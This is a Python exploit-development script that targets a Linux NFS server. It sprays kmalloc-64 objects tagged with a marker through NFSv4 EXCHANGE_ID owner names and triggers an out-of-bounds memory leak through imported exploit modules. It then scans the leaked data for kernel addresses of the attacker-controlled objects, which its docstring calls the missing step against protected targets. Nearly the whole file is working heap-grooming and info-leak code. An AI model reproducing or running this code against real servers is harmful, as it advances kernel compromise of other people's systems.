#!/usr/bin/env python3
"""tg_blobscan.py -- what does the OOB next-page leak contain on a BLOCKED
target, and does it expose absolute addresses of attacker-controlled
kmalloc-64 objects (EXCHANGE_ID owner names)?

Run on the lab VM (blocked state), as root:
  sudo -n env TF_KC=1 FILL=512 BOOT_ID=bs1 TF_LIVE_JSONL=/tmp/bs1.jsonl \
      python3 -u tg_blobscan.py 10.0.3.50 2049

It sprays N EXCHANGE_ID owner names of length 64 whose first 8 bytes are a
unique marker, builds one victim, reads the replay blob, then tests every
canonical pointer word in the blob: does it point at memory that starts with
(or contains) our marker?  Such a word is a leaked address of a controlled
kmalloc-64 chunk, the missing ingredient on blocked targets.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("TF_HOST", "10.0.3.50")
PORT = int(sys.argv[2] if len(sys.argv) > 2 else os.environ.get("TF_PORT", "2049"))
os.environ.setdefault("TF_KC", "1")
os.environ.setdefault("TF_QUIET", "1")
os.environ.setdefault("BOOT_ID", "bs%d" % int(__import__("time").time()))
os.environ.setdefault("TF_LIVE_JSONL", "/tmp/tg_blobscan_%s.jsonl" % os.environ["BOOT_ID"])
os.environ.setdefault("TF_PREFLIGHT", "0")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]

HERE = os.path.dirname(os.path.abspath(__file__))
for p in (HERE, os.path.dirname(HERE), os.path.join(HERE, "experiments")):
    if p not in sys.path:
        sys.path.insert(0, p)

import tf2_endgame2 as T                                      # noqa: E402
import zf_exploit3 as Z                                       # noqa: E402

MARK = 0xA1B2C3D4E5F60718
NSPRAY = int(os.environ.get("NSPRAY", "256"))


def markername(n):
    return struct.pack("<QQQQQQQQ", MARK, n, 0, 0, 0, 0, 0, 0)


def canon(v):
    return 0xffff800000000000 <= v < 0xffffc00000000000 and v % 8 == 0


def main():
    if not T.KCX.on:
        print("[!] need --kc/TF_KC=1")
        return 3
    # 1. spray persistent 64-byte owner names with a unique marker
    socks = []
    made = 0
    try:
        for i in range(4):
            socks.append(Z.Transport(HOST, PORT, {}, "spray%d" % i,
                                     timeout=20))
    except Exception as exc:                                   # noqa: BLE001
        print("[!] spray transport: %r" % (exc,))
    for i in range(NSPRAY):
        s = socks[i % len(socks)]
        try:
            T.xid(s, markername(i), label="spray")
            made += 1
        except Exception as exc:                               # noqa: BLE001
            if made == 0:
                print("[!] spray failed at 0: %r" % (exc,))
            break
    print("[*] sprayed %d/64-byte marker names" % made, flush=True)

    # 2. one victim, wire map, blob
    ch = T._new_chain()
    ch.fill96(why="before the blob scan")
    sid = T.build_victim(ch, None, index=90)
    offmap, blob, info = T.wire_map(ch, sid)
    if offmap is None:
        print("[!] no wire map: %s" % (info,))
        return 3
    print("[*] blob %d bytes, anchor=%s records=%s"
          % (len(blob), info.get("anchor_off"), info.get("records")), flush=True)

    # 3. every canonical pointer word in the blob; does it point at our marker?
    words = set()
    # pointers can sit at any byte offset inside the raw slot/next-page image
    for o in range(0, len(blob) - 8 + 1):
        v = struct.unpack_from("<Q", blob, o)[0]
        if canon(v):
            words.add(v)
    print("[*] canonical pointer words: %d" % len(words), flush=True)
    hits = []
    slab = {}
    for v in sorted(words):
        try:
            raw = T.KCX.read(v & ~7, 64)
        except Exception:                                      # noqa: BLE001
            continue
        if MARK.to_bytes(8, "little") in raw:
            off = raw.find(MARK.to_bytes(8, "little"))
            hits.append((v, off, v & 0x3F))
            if len(hits) >= 40:
                break
        try:
            pg = T.KCX.page(v)
        except Exception:                                      # noqa: BLE001
            pg = None
        if pg:
            slab[(pg["inuse"], pg["objects"])] = slab.get((pg["inuse"], pg["objects"]), 0) + 1
    print("[*] leaked pointers into marker names: %d" % len(hits), flush=True)
    for v, off, a in hits:
        print("    ptr=%#x marker_at=+%d align64=%d" % (v, off, a == 0), flush=True)
    # 4. is the blob's own page a kmalloc-64/96 slab? (relative marker positions)
    mb = struct.pack("<Q", MARK)
    mark_at = [o for o in range(0, len(blob) - 8 + 1) if blob[o:o + 8] == mb]
    print("[*] raw marker values inside the blob at offsets: %s" % mark_at[:20], flush=True)
    print("[*] page[inuse,objects] histogram of pointer targets: %s"
          % sorted(slab.items(), key=lambda kv: -kv[1])[:8], flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
